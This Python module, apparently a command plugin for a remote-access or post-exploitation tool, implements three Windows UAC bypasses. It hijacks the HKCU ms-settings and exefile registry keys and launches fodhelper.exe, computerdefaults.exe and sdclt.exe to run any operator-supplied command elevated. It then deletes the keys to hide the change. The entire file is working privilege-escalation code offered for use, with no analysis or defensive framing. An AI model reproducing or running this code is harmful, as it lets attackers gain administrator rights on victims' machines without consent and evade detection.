import os, sys, ctypes, subprocess, winreg, time

NAME = "uac"


def isadmin(args=None):
    try:
        return "[+] elevated" if ctypes.windll.shell32.IsUserAnAdmin() else "[-] not elevated"
    except Exception as e:
        return f"[!] {e}"


def _runas(path, params=""):
    try:
        rc = ctypes.windll.shell32.ShellExecuteW(None, "runas", path, params, None, 1)
        return rc > 32
    except Exception:
        return False


def elevate(args=None):
    if getattr(sys, "frozen", False):
        exe, params = sys.executable, ""
    else:
        exe, params = sys.executable, f'"{os.path.abspath(sys.argv[0])}"'
    ok = _runas(exe, params)
    return "[+] launched elevated" if ok else "[-] elevation cancelled"


def fodhelper(args):
    cmd = " ".join(args).strip()
    if not cmd:
        return "[!] usage: uacbypass <command>"
    try:
        key_path = r"Software\Classes\ms-settings\shell\open\command"
        winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "", 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)
        subprocess.Popen(["C:\\Windows\\System32\\fodhelper.exe"], close_fds=True)
        time.sleep(2.5)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key_path + r"\command")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell\open\command")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell\open")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings\shell")
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings")
        except OSError:
            pass
        return f"[+] fodhelper triggered: {cmd}"
    except Exception as e:
        return f"[!] {e}"


def computerdefaults(args):
    cmd = " ".join(args).strip()
    if not cmd:
        return "[!] usage: uacbypass3 <command>"
    try:
        key_path = r"Software\Classes\ms-settings\shell\open\command"
        winreg.CreateKey(winreg.HKEY_CURRENT_USER, key_path)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "", 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
        winreg.CloseKey(key)
        subprocess.Popen(["C:\\Windows\\System32\\computerdefaults.exe"], close_fds=True)
        time.sleep(2.5)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, r"Software\Classes\ms-settings")
        except OSError:
            pass
        return f"[+] computerdefaults triggered: {cmd}"
    except Exception as e:
        return f"[!] {e}"


def sdclt(args):
    cmd = " ".join(args).strip()
    if not cmd:
        return "[!] usage: uacbypass2 <command>"
    try:
        kp = r"Software\Classes\exefile\shell\runas\command"
        winreg.CreateKey(winreg.HKEY_CURRENT_USER, kp)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, kp, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "", 0, winreg.REG_SZ, cmd)
        winreg.SetValueEx(key, "IsolatedCommand", 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key)
        subprocess.Popen(["C:\\Windows\\System32\\sdclt.exe", "/KICKOFFELEVATINGENABLEMENT"], close_fds=True)
        time.sleep(2.5)
        try:
            winreg.DeleteKey(winreg.HKEY_CURRENT_USER, kp)
        except OSError:
            pass
        return f"[+] sdclt triggered: {cmd}"
    except Exception as e:
        return f"[!] {e}"


COMMANDS = {
    "isadmin": isadmin,
    "elevate": elevate,
    "uacbypass": fodhelper,
    "uacbypass2": sdclt,
    "uacbypass3": computerdefaults,
}
